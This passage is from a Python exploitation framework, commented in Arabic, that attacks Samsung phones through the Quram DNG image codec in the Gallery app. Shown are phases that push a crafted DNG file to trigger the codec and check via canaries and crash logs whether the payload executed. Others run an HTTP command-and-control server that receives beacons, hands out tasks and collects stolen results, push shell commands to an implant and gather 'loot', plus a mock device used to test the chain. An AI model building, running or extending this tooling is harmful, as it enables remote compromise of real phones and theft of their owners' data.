    rep = jr("generate_report.json") or {}
    canary = a.canary or rep.get("canary")
    if not canary:
        print("    ! no canary — run generate first")
        return 2
    v = jr("verify.json") or {}
    if v.get("canary") != canary:
        print(f"    ! verify.json canary {v.get('canary')} != {canary} — reset")
        v = {"canary": canary, "ts": int(time.time()), "found": [], "net": [],
             "stale": [], "fired": False}
    since = int(v.get("ts") or 0)
    found, loaded, stale, owners = [], [], [], {}
    for d in DROP_STATIC + APP_DROPS:
        rc, out, _ = ADB.sh(f"ls {d} 2>/dev/null")
        if rc != 0:
            continue
        for name in out.split():
            p = f"{d}/{name}"
            rc2, txt, _ = ADB.sh(f"cat {p} 2>/dev/null")
            if canary not in txt:
                continue
            mt = _rmtime(p)
            if mt and mt < since - 2:
                stale.append(p)
                continue
            found.append(p)
            m = re.search(r"uid=(\d+)", txt)
            if m:
                owners[p] = m.group(1)
            (WORK / f"canary_{Path(d).name}_{name}").write_text(txt)
    for line in logcat_dump(2000, tags=("qrecon",), fmt="epoch").splitlines():
        parts = line.split()
        try:
            ts = float(parts[0])
        except (IndexError, ValueError):
            continue
        if ts >= since and canary in line:
            found.append("logcat:qrecon")
            break
    for pkg in ("com.sec.android.gallery3d", "com.samsung.ipservice"):
        p = ADB.sh(f"pidof {pkg}")[1].strip()
        if p and proc_quram(p):
            loaded.append(f"maps:{pkg}")
    found = sorted(set(found))
    loaded = sorted(set(loaded))
    net = list(v.get("net") or [])
    # fired = دليل تنفيذ فقط (canary أو beacon). تحميل quram دليل أضعف
    # يُسجَّل في loaded ولا يرفع fired.
    v.update({"found": found, "loaded": loaded, "net": net, "owners": owners,
              "stale": sorted(set(stale)), "fired": bool(found or net)})
    v["verdict"] = ("executed" if v["fired"] else
                    "loaded-only" if (loaded or (jr("dex_run.json") or {}).get("quram"))
                    else "none")
    jw("verify.json", v)
    print(f"    fired={v['fired']} verdict={v['verdict']} found={found} "
          f"loaded={loaded} stale={v['stale']}")
    if owners:
        print(f"    uid(s) من الملفات: {owners}")
    if v["verdict"] == "loaded-only":
        print("    ~ quram محمّلة فقط — لا دليل أن الحمولة نفّذت")
    return 0 if v["fired"] else 1

def ph_persist(a):
    res = {"writable": [], "media_id": None}
    for d in APP_DROPS + DROP_STATIC + ["/sdcard/Download", "/sdcard/DCIM"]:
        c = f"mkdir -p {d} 2>/dev/null && : >{d}/.w && rm -f {d}/.w"
        if ADB.sh(c)[0] == 0:
            res["writable"].append(d)
    if a.file:
        res["media_id"] = push_scan(a.file)
    jw("persist.json", res)
    print(f"    writable={len(res['writable'])} media_id={res['media_id']}")
    return 0 if res["writable"] else 1


def ph_evidence(a):
    if not a.file:
        print("    ! -f payload.dng")
        return 2
    ev = {"file": a.file, "ts": int(time.time()), "steps": {},
          "verdict": "not_reached"}
    d = jr("dex_run.json") or {}
    ev["steps"]["dex_quram"] = bool(d.get("quram"))
    ADB.sh("logcat -c")
    ADB.sh("logcat -b crash -c")
    mid = push_scan(a.file, max(a.wait, 12))
    if not mid:
        print("    ! media insert فشل — لا دليل ممكن")
        return 2
    probe(a.file, "android.intent.action.VIEW", MIME, None, f"{MS}/{mid}", a.wait)
    pid = ADB.sh("pidof com.samsung.ipservice")[1].strip()
    ev["steps"]["ipservice_running"] = bool(pid)
    if pid:
        ev["steps"]["quram_mapped"] = proc_quram(pid)
    gpid = ADB.sh("pidof com.sec.android.gallery3d")[1].strip()
    ev["steps"]["gallery_running"] = bool(gpid)
    if gpid:
        ev["steps"]["quram_mapped_gallery"] = proc_quram(gpid)
    crash = logcat_dump(400, buf="crash")
    ev["steps"]["crash_in_quram"] = "quram" in crash.lower()
    # الانهيار يُثبت فقط بـ tombstone: إشارة، لا بكلمة عابرة في البافر.
    ev["steps"]["tombstone_sigsegv"] = ("signal 11" in crash.lower()
                                        or "sigsegv" in crash.lower())
    (WORK / "crash.txt").write_text(crash)
    canary = (jr("generate_report.json") or {}).get("canary")
    seen = False
    if canary:
        for d in DROP_STATIC + APP_DROPS:
            rc, out, _ = ADB.sh(f"grep -l {canary} {d}/* 2>/dev/null")
            if rc == 0 and out.strip():
                seen = True
                break
        if not seen:
            seen = canary in logcat_dump(2000, tags=("qrecon",))
    ev["steps"]["canary_seen"] = seen
    if ev["steps"]["crash_in_quram"] and ev["steps"]["tombstone_sigsegv"]:
        v = "crash_in_quram"
    elif seen:
        v = "canary_executed"
    elif (ev["steps"].get("quram_mapped") or ev["steps"].get("quram_mapped_gallery")
          or ev["steps"]["dex_quram"]):
        v = "library_loaded"
    else:
        v = "not_reached"
    ev["verdict"] = v
    ev["legacy_verdict"] = {"crash_in_quram": "crashed",
                            "canary_executed": "parsed",
                            "library_loaded": "loaded"}.get(v, v)
    jw("evidence.json", ev)
    print(f"    verdict={v}")
    return 0 if v != "not_reached" else 1


def _http_read(c):
    c.settimeout(3)
    buf = b""
    while b"\r\n\r\n" not in buf and len(buf) < 8192:
        d = c.recv(4096)
        if not d:
            break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    req = lines[0].decode("utf-8", "replace") if lines else ""
    clen = 0
    for h in lines[1:]:
        if h.lower().startswith(b"content-length:"):
            try:
                clen = int(h.split(b":", 1)[1])
            except ValueError:
                clen = 0
    body = rest
    while len(body) < clen:
        d = c.recv(65536)
        if not d:
            break
        body += d
    return req, body

def ph_c2(a):
    qd = WORK / "c2"
    qd.mkdir(parents=True, exist_ok=True)
    qf = qd / "queue.txt"
    if a.c2_cmd:
        qf.write_text(a.c2_cmd.rstrip("\n") + "\n")
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((a.c2_host or "0.0.0.0", a.c2_port))
        srv.listen(16)
        srv.settimeout(1.0)
    except OSError as ex:
        srv.close()
        print(f"    ! bind {a.c2_host or '0.0.0.0'}:{a.c2_port} — {ex}")
        return 2
    print(f"    listening :{a.c2_port} / {a.wait}s  queue={qf}")
    v = jr("verify.json") or {}
    rep = jr("generate_report.json") or {}
    if rep.get("canary") and v.get("canary") != rep["canary"]:
        v = {"canary": rep["canary"], "found": [], "stale": [], "fired": False}
    if not v.get("fired") and not v.get("found"):
        v["ts"] = int(time.time())
    jw("verify.json", v)
    got, end = [], time.time() + a.wait
    while time.time() < end:
        try:
            c, addr = srv.accept()
        except socket.timeout:
            continue
        try:
            req, body = _http_read(c)
            parts = req.split()
            path = parts[1] if len(parts) > 1 else "/"
            code, out = 404, b""
            if path.startswith("/b/"):
                tok = path[3:].split("/")[0]
                got.append({"kind": "beacon", "from": addr[0], "canary": tok})
                print(f"    beacon {addr[0]} {tok}")
                code, out = 200, b"ok"
            elif path.startswith("/t/"):
                tok = path[3:].split("/")[0]
                pend = qf.read_text().splitlines() if qf.exists() else []
                if pend:
                    out = (pend[0] + "\n").encode()
                    qf.write_text("\n".join(pend[1:]) + ("\n" if pend[1:] else ""))
                    print(f"    task -> {addr[0]} {pend[0][:60]}")
                code = 200 if out else 204
            elif path.startswith("/r/"):
                tok = path[3:].split("/")[0] or "unknown"
                lp = qd / f"{tok}.log"
                if lp.exists() and lp.stat().st_size > 0:
                    with lp.open("ab") as fh:
                        fh.write(b"\n---\n")
                with lp.open("ab") as fh:
                    fh.write(body)
                got.append({"kind": "result", "from": addr[0],
                            "canary": tok, "bytes": len(body)})
                print(f"    result {addr[0]} {tok} {len(body)}B")
                code, out = 200, b"ok"
            c.sendall(b"HTTP/1.0 %d X\r\nContent-Length: %d\r\n\r\n"
                      % (code, len(out)) + out)
        except Exception as ex:
            print(f"    ! {type(ex).__name__}: {ex}")
        finally:
            c.close()
    srv.close()
    v = jr("verify.json") or {}
    v["net"] = sorted({g["canary"] for g in got if g.get("canary")})
    v["fired"] = bool(v.get("found") or v["net"])
    jw("verify.json", v)
    jw("c2.json", got)
    return 0 if got else 1


def ph_loot(a):
    qd = WORK / "c2"
    if not qd.exists():
        print("    ! no c2 dir — run c2 --c2-cmd loot")
        return 2
    out = Path(a.out).parent / "loot"
    out.mkdir(parents=True, exist_ok=True)
    n = 0
    for p in sorted(qd.glob("*.log")):
        dst = out / p.name
        dst.write_bytes(p.read_bytes())
        print(f"    {dst} {dst.stat().st_size}B")
        n += 1
    print(f"    {n} file(s)")
    return 0 if n else 1

def ph_agent(a):
    if a.agent_cmd:
        tmp = WORK / "cmd.sh"
        tmp.write_text(a.agent_cmd + "\n")
        sent = 0
        for d in DROP_STATIC:
            ADB.sh(f"mkdir -p {d} 2>/dev/null")
            if ADB.run("push", str(tmp), f"{d}/cmd")[0] == 0:
                sent += 1
        print(f"    cmd -> {sent} drop(s)")
        time.sleep(a.wait)
    got = []
    for d in DROP_STATIC + APP_DROPS:
        rc, out, _ = ADB.sh(f"ls -1 {d} 2>/dev/null")
        if rc != 0 or not out.strip():
            continue
        for name in ("out", "beacon", "hit", "done", "p"):
            if name not in out.split():
                continue
            local = WORK / f"agent_{Path(d).name}_{name}"
            if ADB.run("pull", f"{d}/{name}", str(local))[0] == 0:
                got.append(local)
                if name == "out":
                    print(local.read_text(errors="replace")[-4000:])
    jw("agent.json", {"drops": [str(g) for g in got]})
    return 0 if got else 1


def ph_diagnose(a):
    d = WORK / f"diag_{time.strftime('%Y%m%d_%H%M%S')}"
    d.mkdir(parents=True, exist_ok=True)
    pairs = (("logcat.txt", "logcat -d -t 4000 -v threadtime"),
             ("crash.txt", "logcat -b crash -d -t 500"),
             ("quram.txt", "logcat -d -t 2000 -s QuramDng:* QuramCodec:* quram:*"),
             ("extractor.txt", "dumpsys media.extractor"),
             ("ps.txt", "ps -A"),
             ("selinux.txt", "getenforce"),
             ("mounts.txt", "mount"),
             ("packages.txt", "pm list packages -f | grep -Ei 'gallery|ipservice|cmh|photo'"))
    for name, cmd in pairs:
        (d / name).write_text(ADB.sh(cmd, timeout=60)[1])
    for pkg in PKGS:
        p = ADB.sh(f"pidof {pkg}")[1].strip()
        if p:
            (d / f"maps_{pkg}.txt").write_text(ADB.sh(f"cat /proc/{p}/maps")[1])
    print(f"    -> {d}")
    return 0


def _selftest_line():
    st = jr("selftest.json") or {}
    if not st:
        return "none"
    m = st.get("mock") or {}
    tot = int(m.get("total") or 0)
    ok = tot - len(m.get("failed") or [])
    dev = (st.get("device") or {}).get("status", "?")
    return f"mock {ok}/{tot} device={dev}"


def ph_report(a):
    dev = jr("device_info.json")
    lib = jr("library_info.json")
    elf = jr("elf_analysis.json")
    val = jr("validation_report.json")
    ev = jr("evidence.json")
    tgt = jr("target.json") or {}
    ver = jr("verify.json")
    trig = jr("trigger.json")
    ctx = jr("context.json")
    dr = jr("dex_run.json") or {}
    v = assess(dev, lib, elf, tgt)
    gaps = tgt.get("gaps") or exploit_gaps(tgt)
    L = [f"MODEL: {(dev or {}).get('props', {}).get('ro.product.model', '?')}",
         f"LIBRARY: {'FOUND' if (lib or {}).get('found') else 'MISSING'}",
         f"IDENTITY: {(tgt.get('identity') or {}).get('verdict', 'unchecked')} "
         f"{(tgt.get('identity') or {}).get('sha256', '-')[:16]}",
         f"STATE: {tgt.get('state', 'unchecked')}",
         f"ELF: {'OK' if tgt.get('exploit_ok') else 'PARTIAL'} "
         f"gaps={len(gaps)} problems={len(tgt.get('problems') or [])}",
         f"BUILD: {'OK' if (val or {}).get('ok') else 'FAILED'}",
         f"TRIGGER: {len((trig or {}).get('hits') or [])} quram-hit(s)",
         f"DEX: {'quram' if dr.get('quram') else 'no quram'}",
         f"SELFTEST: {_selftest_line()}",
         f"CONTEXTS: {len((ctx or {}).get('channels') or {})} measured",
         f"FIRED: {(ver or {}).get('fired')}",
         f"STALE: {len((ver or {}).get('stale') or [])}",
         f"REACH: {(ev or {}).get('verdict', 'N/A')}",
         f"CONSISTENCY: {'OK' if consistency()['ok'] else 'MIXED'}",
         f"VULNERABLE: {v['vulnerable']}"]
    for r in v["reasons"]:
        L.append(f"  - {r}")
    for p in (tgt.get("problems") or []):
        L.append(f"  ! {p}")
    if gaps:
        L.append("NEXT:")
        for g in gaps:
            L.append(f"  * {g}  →  {FILL_HINT.get(g, '?')}")
    txt = "\n".join(L)
    (WORK / "summary.txt").write_text(txt + "\n")
    print("\n" + txt)
    return 0 if (WORK / "summary.txt").exists() else 1


def ph_arm(a):
    a.apply = True
    if exploit_gaps(jr("target.json") or {}):
        print("[*] resolve")
        ph_resolve(a)
    t = jr("target.json") or {}
    if not t.get("exploit_ok"):
        print("    ! target not validated")
        for p in (t.get("problems") or []):
            print(f"    ! {p}")
        if t.get("gaps"):
            ph_fill(a)
        return 2
    print("[*] generate")
    a.file = None
    if ph_generate(a) != 0:
        return 2
    a.file = a.out
    print("[*] dex")
    a.install = True
    ph_dex(a)
    print("[*] check")
    if ph_check(a) != 0:
        return 3
    print("[*] trigger")
    ph_trigger(a)
    print("[*] verify")
    return ph_verify(a)

# ---------------------------------------------------------------- mock lab

MOCK_T, MOCK_R, MOCK_D = 0x400, 0x1400, 0x1800
MOCK_DS, MOCK_DY, MOCK_RL = 0x1C00, 0x2000, 0x2200
MOCK_SS, MOCK_SH, MOCK_SIZE = 0x2400, 0x2600, 0x2800


def _elf_shell(buf, secs, names):
    shstr = bytearray(b"\x00")
    offs = []
    for n in names:
        offs.append(len(shstr))
        shstr += n.encode() + b"\x00"
    buf[MOCK_SS:MOCK_SS + len(shstr)] = shstr
    sh = MOCK_SH
    for i, (nm, typ, fl, ad, of, sz, lk, inf, al, en) in enumerate(secs):
        struct.pack_into("<IIQQQQIIQQ", buf, sh + i * 64, offs[nm] if isinstance(nm, int)
                         else offs[i], typ, fl, ad, of, sz, lk, inf, al, en)
    buf[0:16] = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\x00" * 8
    struct.pack_into("<HHIQQQIHHHHHH", buf, 16, 3, 183, 1, 0, 64, sh,
                     0, 64, 56, 1, 64, len(secs), len(secs) - 1)
    struct.pack_into("<IIQQQQQQ", buf, 64, 1, 7, 0, 0, 0, MOCK_SIZE,
                     MOCK_SIZE, 0x1000)


def build_mock_lib(path):
    buf = bytearray(MOCK_SIZE)
    buf[MOCK_T + 0x10:MOCK_T + 0x18] = bytes.fromhex("e00313aa100000 94"
                                                    .replace(" ", ""))
    buf[MOCK_T + 0x20:MOCK_T + 0x30] = bytes.fromhex("080040f901010091e00313aa00013fd6")
    buf[MOCK_T + 0x40:MOCK_T + 0x50] = bytes.fromhex("681e40f9600640f9210040f900013fd6")
    buf[MOCK_T + 0x60:MOCK_T + 0x70] = bytes.fromhex("689644f981820091e00313aa00013fd6")
    buf[MOCK_T + 0x80:MOCK_T + 0x88] = bytes.fromhex("089c40f9f30300aa")

    nm = [b"24QuramDngOpcodeTrimBounds\x00", b"22QuramDngOpcodeMapTable\x00",
          b"28QuramDngOpcodeDeltaPerColumn\x00"]
    buf[MOCK_R:MOCK_R + len(nm[0])] = nm[0]
    buf[MOCK_R + 0x20:MOCK_R + 0x20 + len(nm[1])] = nm[1]
    buf[MOCK_R + 0x40:MOCK_R + 0x40 + len(nm[2])] = nm[2]

    # vtable واقعية: [offset-to-top][typeinfo][6 مدخل]؛ _ZTV يشير إلى الرأس
    # (base) وليس إلى vtable، وvtable = base + 16.
    vts = [(0x1800, 0x1850, 0x420), (0x1870, 0x18C0, 0x460),
           (0x18E0, 0x1930, 0x480)]
    for i, (base, ti, fn) in enumerate(vts):
        struct.pack_into("<QQ", buf, base, 0, ti)
        for j in range(2, 8):
            struct.pack_into("<Q", buf, base + j * 8, fn)
        struct.pack_into("<QQ", buf, ti, 0x1A80, MOCK_R + i * 0x20)

    dyn = bytearray(b"\x00")
    doff = {"": 0}
    for n in ("__system_property_get", "qpng_check_fp_number", "qpng_write_IHDR",
              "qpng_read_data", "_ZTI24QuramDngOpcodeTrimBounds",
              "_ZTI22QuramDngOpcodeMapTable", "_ZTI28QuramDngOpcodeDeltaPerColumn",
              "_ZTV24QuramDngOpcodeTrimBounds", "_ZTV22QuramDngOpcodeMapTable",
              "_ZTV28QuramDngOpcodeDeltaPerColumn"):
        doff[n] = len(dyn)
        dyn += n.encode() + b"\x00"
    buf[MOCK_DS:MOCK_DS + len(dyn)] = dyn

    syms = [("", 0, 0), ("__system_property_get", 0x1A00, 6),
            ("qpng_check_fp_number", 0x1A08, 6), ("qpng_write_IHDR", 0x1A10, 6),
            ("qpng_read_data", 0x1A18, 6),
            ("_ZTI24QuramDngOpcodeTrimBounds", 0x1850, 6),
            ("_ZTI22QuramDngOpcodeMapTable", 0x18C0, 6),
            ("_ZTI28QuramDngOpcodeDeltaPerColumn", 0x1930, 6),
            ("_ZTV24QuramDngOpcodeTrimBounds", 0x1800, 6),
            ("_ZTV22QuramDngOpcodeMapTable", 0x1870, 6),
            ("_ZTV28QuramDngOpcodeDeltaPerColumn", 0x18E0, 6)]
    for i, (n, val, shn) in enumerate(syms):
        if not n:
            continue
        struct.pack_into("<IBBHQQ", buf, MOCK_DY + i * 24, doff[n], 0x11, 0, shn, val, 8)

    for i, n in enumerate(("__system_property_get", "qpng_check_fp_number",
                           "qpng_write_IHDR", "qpng_read_data")):
        struct.pack_into("<QQq", buf, MOCK_RL + i * 24, 0x1A00 + i * 8,
                         ((i + 1) << 32) | 1025, 0)

    names = ["", ".dynsym", ".dynstr", ".rela.dyn", ".text", ".rodata",
             ".data.rel.ro", ".shstrtab"]
    secs = [(0, 0, 0, 0, 0, 0, 0, 0, 0, 0),
            (1, 11, 2, MOCK_DY, MOCK_DY, len(syms) * 24, 2, 1, 8, 24),
            (2, 3, 2, MOCK_DS, MOCK_DS, len(dyn), 0, 0, 1, 0),
            (3, 4, 2, MOCK_RL, MOCK_RL, 96, 1, 0, 8, 24),
            (4, 1, 6, MOCK_T, MOCK_T, 0x1000, 0, 0, 16, 0),
            (5, 1, 2, MOCK_R, MOCK_R, 0x400, 0, 0, 16, 0),
            (6, 1, 3, MOCK_D, MOCK_D, 0x400, 0, 0, 16, 0),
            (7, 3, 0, MOCK_SS, MOCK_SS, 64, 0, 0, 1, 0)]
    _elf_shell(buf, secs, names)
    Path(path).write_bytes(bytes(buf))
    return path

def build_mock_libc(path):
    size = 0x2000
    buf = bytearray(size)
    dyn = bytearray(b"\x00")
    offs = {"": 0}
    for n in ("__system_property_get", "system"):
        offs[n] = len(dyn)
        dyn += n.encode() + b"\x00"
    ds, dy, rl, ss, sh = 0x400, 0x500, 0x700, 0x800, 0xA00
    buf[ds:ds + len(dyn)] = dyn
    for i, (n, val) in enumerate((("__system_property_get", 0x800), ("system", 0x1000))):
        struct.pack_into("<IBBHQQ", buf, dy + (i + 1) * 24, offs[n], 0x12, 0, 4, val, 0)
    names = ["", ".dynsym", ".dynstr", ".text", ".shstrtab"]
    shstr = bytearray(b"\x00")
    noffs = []
    for n in names:
        noffs.append(len(shstr))
        shstr += n.encode() + b"\x00"
    buf[ss:ss + len(shstr)] = shstr
    secs = [(0, 0, 0, 0, 0, 0, 0, 0, 0, 0),
            (1, 11, 2, dy, dy, 72, 2, 1, 8, 24),
            (2, 3, 2, ds, ds, len(dyn), 0, 0, 1, 0),
            (3, 1, 6, 0x800, 0x800, 0x1000, 0, 0, 16, 0),
            (4, 3, 0, ss, ss, len(shstr), 0, 0, 1, 0)]
    for i, (nm, typ, fl, ad, of, sz, lk, inf, al, en) in enumerate(secs):
        struct.pack_into("<IIQQQQIIQQ", buf, sh + i * 64, noffs[i], typ, fl, ad, of, sz, lk, inf, al, en)
    buf[0:16] = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\x00" * 8
    struct.pack_into("<HHIQQQIHHHHHH", buf, 16, 3, 183, 1, 0, 64, sh,
                     0, 64, 56, 1, 64, len(secs), len(secs) - 1)
    struct.pack_into("<IIQQQQQQ", buf, 64, 1, 7, 0, 0, 0, size, size, 0x1000)
    Path(path).write_bytes(bytes(buf))
    return path


class MockAdb:
    """جهاز سامسونج قديم وهمي: FS في الذاكرة، Gallery موجودة وتحمّل quram."""

    PROPS = {"ro.product.manufacturer": "samsung", "ro.product.model": "SM-G975F",
             "ro.product.device": "beyond2", "ro.build.version.release": "12",
             "ro.build.version.sdk": "31", "ro.product.cpu.abi": "arm64-v8a",
             "ro.build.version.security_patch": "2025-02-01",
             "ro.vendor.build.security_patch": "2025-02-01",
             "ro.build.display.id": "SP1A.210812.016",
             "ro.build.fingerprint": "samsung/beyond2/beyond2:12/SP1A:user/release-keys"}
    TABLE = """Activity Resolver Table:
    MIME Typed Actions:
      android.intent.action.VIEW:
        image/x-adobe-dng
          cmp=com.sec.android.gallery3d/.app.GalleryActivity
        image/*
          cmp=com.sec.android.gallery3d/.app.GalleryActivity
"""

    def __init__(self, qd):
        self.qd = Path(qd)
        self.fs = {}
        self.s = None
        self.canary = (jr("generate_report.json") or {}).get("canary")
        self.launches = 0
        self.unknown = []

    def _canary(self):
        """الـcanary الحالي: generate_report يُكتب بعد بناء الـmock، فاللقطة
        في __init__ تتقادم ويحمل الملف الوهمي canary تشغيل سابق فيسقط verify."""
        return (jr("generate_report.json") or {}).get("canary") or self.canary

    def _read(self, p):
        if p in self.fs:
            return self.fs[p]
        c = self.qd / os.path.basename(p)
        return c.read_bytes() if c.exists() else None

    def run(self, *args, timeout=30):
        a = list(args)
        if not a:
            return 0, "", ""
        if a[0] == "get-state":
            return 0, "device", ""
        if a[0] == "push" and len(a) >= 3:
            src = Path(a[1])
            if not src.exists():
                return 1, "", "no such file"
            self.fs[a[2]] = src.read_bytes()
            return 0, "", ""
        if a[0] == "pull" and len(a) >= 3:
            data = self._read(a[1])
            if data is None:
                return 1, "", "no such file"
            Path(a[2]).write_bytes(data)
            return 0, "", ""
        return 0, "", ""

    def sh(self, c, **k):
        c = c.replace(" 2>/dev/null", "").strip()
        if c.startswith("grep -l "):
            _, _, pat, glob = c.split(None, 3)
            base = os.path.dirname(glob)
            hits = [p for p in self.fs if os.path.dirname(p) == base
                    and pat in (self._read(p) or b"").decode("utf-8", "replace")]
            return (0, "\n".join(hits) + "\n", "") if hits else (1, "", "")
        if c.startswith("getprop "):
            return 0, self.PROPS.get(c[8:].strip(), ""), ""
        if " > " in c and c.startswith(("cat ", "su -c 'cat ")):
            body = c.split("'")[1] if c.startswith("su") else c
            src, dst = body.split(" > ", 1)
            data = self._read(src.replace("cat ", "").strip())
            if data is None:
                return 1, "", ""
            self.fs[dst.strip()] = data
            return 0, "", ""
        if c.startswith("cp ") and len(c.split()) == 3:
            _, s, d = c.split()
            data = self._read(s)
            if data is None:
                return 1, "", ""
            self.fs[d] = data
            return 0, "", ""
        if c.startswith("cat "):
            data = self._read(c[4:].strip())
            return (0, data.decode("utf-8", "replace"), "") if data is not None else (1, "", "")
        if c.startswith("rm -f "):
            self.fs.pop(c[6:].strip(), None)
            return 0, "", ""
        if c.startswith("[ -e "):
            return 0, "y\n", ""
        if c.startswith("mkdir ") or c.startswith("chmod ") or c.startswith(": >"):
            return 0, "", ""
        if c.startswith("pm path "):
            return 0, "package:/data/app/base.apk\n", ""
        if c.startswith("dumpsys package "):
            pkg = c.split()[-1]
            return 0, self.TABLE if pkg == "com.sec.android.gallery3d" else "", ""
        if c.startswith("dumpsys "):
            return 0, "", ""
        if c.startswith("content query"):
            for p in self.fs:
                if p in c:
                    return 0, f"Row: 0 _id=1, _data={p}\n", ""
            return 0, "", ""
        if c.startswith("content insert"):
            return 0, "", ""
        if c.startswith("content delete") or c.startswith("content call"):
            return 0, "", ""
        if c.startswith("am start") or c.startswith("am startservice"):
            self.launches += 1
            c_ = self._canary()
            if c_:
                self.fs["/data/local/tmp/.qr/out"] = (
                    f"[implant] start uid=10234 pkg=com.sec.android.gallery3d "
                    f"canary={c_}\nquram: 7\n").encode()
            return 0, "Starting: Intent\nStatus: ok\n", ""
        if c.startswith("am broadcast"):
            return 0, "", ""
        if c.startswith("ps -A"):
            return 0, "  PID NAME\n 4211 com.sec.android.gallery3d\n", ""
        if c.startswith("grep -c quram"):
            return 0, "7\n", ""
        if c.startswith("pidof "):
            return 0, "4211\n", ""
        if c.startswith("stat -c %Y"):
            return 0, f"{int(time.time())}\n", ""
        if c.startswith("logcat -b crash"):
            return 0, "", ""
        if c.startswith("logcat -d -t 2000 -v epoch -s qrecon"):
            c_ = self._canary()
            if c_ and self.launches:
                return 0, f"{time.time():.3f} 4211 4211 I qrecon : implant {c_}\n", ""
            return 0, "", ""
        if c.startswith("logcat -d -t 4000"):
            return 0, "", ""
        if c.startswith("logcat -c"):
            return 0, "", ""
        if c.startswith("ls -1 ") or c.startswith("ls "):
            d = c.split()[-1]
            names = [os.path.basename(p) for p in self.fs if os.path.dirname(p) == d]
            return 0, "\n".join(names) + ("\n" if names else ""), ""
        if c.startswith("logcat "):
            return 0, "", ""
        # نجاح صامت لأمر غير معروف كان يخفي فجوات المحاكي.
        self.unknown.append(c)
        return 1, "", ""

    def prop(self, k):
        return self.PROPS.get(k, "")


def ph_mock(a):
    qd = WORK / "mock"
    qd.mkdir(parents=True, exist_ok=True)
    lib = qd / "libimagecodec.quram.so"
    libc = qd / "libc.so"
    build_mock_lib(lib)
    build_mock_libc(libc)
    jw("library_info.json", {"abi": "arm64-v8a",
                             "found": [{"name": lib.name, "path": "/system/lib64/" + lib.name,
                                        "size": lib.stat().st_size, "sha256": "mock"}],
                             "unreadable": [], "from_apk": []})
    jw("device_info.json", {"serial": "mock", "props": MockAdb.PROPS,
                            "packages": {}, "connected": True})
    na = argparse.Namespace(
        serial="mock", work=str(WORK), file=str(lib), out=str(WORK / "IMG.dng"),
        payload=None, cmdline=None, cover="auto", no_cover=False, size=None,
        plain=False, libc=str(libc), rtti=None, ztv=None, name=None,
        jump_table=None, jump_base=None, jop_base=None, set=None, apply=True,
        install=False, strict=False, no_persist=False, dwell=5, loot_paths=None,
        dex_script=None, delta_encoding="f32", plane_mode="absolute",
        param_layout="spec", mime=None, package="com.sec.android.gallery3d",
        canary=None, c2_host=None, c2_port=8080, c2_cmd=None, agent_cmd=None,
        wait=1, all_hits=False, matrix=False, fast=False, uri=None,
        no_send=False, budget=240, limit=40, plane=None, planes=None,
        dex=None, build=False, allow_mismatch=False, no_device=False)
    global ADB
    old = ADB
    ADB = MockAdb(qd)
    try:
        print("[mock] resolve")
        if ph_resolve(na) != 0:
            print("[mock] FAIL at resolve")
            return 3
        t = jr("target.json") or {}
        print(f"[mock] target ok={t.get('exploit_ok')} "
              f"gaps={t.get('gaps')} problems={t.get('problems')}")
        if not t.get("exploit_ok"):
            print("[mock] FAIL target not validated")
            return 3
        na.file = None
        print("[mock] generate")
        if ph_generate(na) != 0:
            print("[mock] FAIL at generate")
            return 4
        na.file = na.out
        print("[mock] trigger")
        if ph_trigger(na) != 0:
            print("[mock] FAIL at trigger")
            return 5
        print("[mock] verify")
        if ph_verify(na) != 0:
            print("[mock] FAIL at verify")
            return 6
        print("[mock] report")
        ph_report(na)
        if ADB.unknown:
            print(f"[mock] ~ {len(ADB.unknown)} أمر غير معروف: "
                  + "; ".join(sorted(set(ADB.unknown))[:8]))
        print("[mock] result=PASS")
        return 0
    finally:
        ADB = old

def device_selftest():
    """فحص حي على جهاز متصل — يميّز التنفيذ الحقيقي عن المحاكاة."""
    r = {"status": "skip", "checks": [], "model": None, "serial": None}
    if not ADB:
        r["reason"] = "no adb wrapper"
        return r
    rc, out, err = ADB.run("get-state", timeout=10)
    if rc != 0 or "device" not in out:
        r["reason"] = (err or out or "no device").strip()[:80]
        print(f"    SKIP device ({r['reason']})")
        return r

    def chk(name, ok, note=""):
        r["checks"].append({"name": name, "ok": bool(ok), "note": note})
        print(f"    {'ok  ' if ok else 'FAIL'} device.{name} {note}")

    r["serial"] = ADB.serial
    man = ADB.prop("ro.product.manufacturer")
    mod = ADB.prop("ro.product.model")
    sdk = ADB.prop("ro.build.version.sdk")
    patch = (ADB.prop("ro.vendor.build.security_patch")
             or ADB.prop("ro.build.version.security_patch"))
    r["model"] = f"{man} {mod}".strip()
    chk("samsung", man.lower() == "samsung", man or "-")
    chk("sdk", sdk.isdigit() and int(sdk) >= 29, sdk or "-")
    try:
        t = tuple(int(x) for x in patch.split("-"))
        chk("patch_parsed", len(t) == 3, patch or "-")
        chk("patch_below_floor", t < PATCH_FLOOR, f"{patch} vs 2025-04-01")
    except ValueError:
        chk("patch_parsed", False, patch or "-")
    rp = ADB.sh("pm path com.sec.android.gallery3d")[1].strip()
    chk("gallery_installed", rp.startswith("package:"), rp[:60] or "-")
    tmp = "/data/local/tmp/.qr_st"
    chk("shell_write", ADB.sh(f"printf q > {tmp}")[0] == 0, tmp)
    chk("shell_roundtrip", ADB.sh(f"cat {tmp}")[1].strip() == "q", tmp)
    ADB.sh(f"rm -f {tmp}")
    dump = logcat_dump(20, tags=("qrecon",))
    chk("logcat", dump is not None, f"{len((dump or '').splitlines())} lines")
    pid = ADB.sh("pidof com.sec.android.gallery3d")[1].strip()
    chk("gallery_running", bool(pid), pid or "not running")
    if pid:
        chk("quram_visible", proc_quram(pid) is not False,
            "maps ممنوع -> سقوط logcat مقبول")
    r["status"] = "ok" if all(c["ok"] for c in r["checks"]) else "fail"
    return r


def ph_selftest(a):
    def _tmp():
        d = Path(os.environ.get("TMPDIR") or "/tmp") / "qrecon_ra"
        d.mkdir(parents=True, exist_ok=True)
        return d

    def lst(*ops):
        """حمولة OpcodeList3 بعدّ صحيح: البنية تبدأ بعدد العناصر."""
        return struct.pack(">I", len(ops)) + b"".join(ops)

    def t_dex_magic():
        d = build_dex()
        assert d[:8] == b"dex\n035\x00"
        assert struct.unpack_from("<I", d, 0x20)[0] == len(d)

    def t_dex_checksum():
        d = build_dex()
        assert zlib.adler32(d[0x0C:]) & 0xFFFFFFFF == struct.unpack_from("<I", d, 0x08)[0]
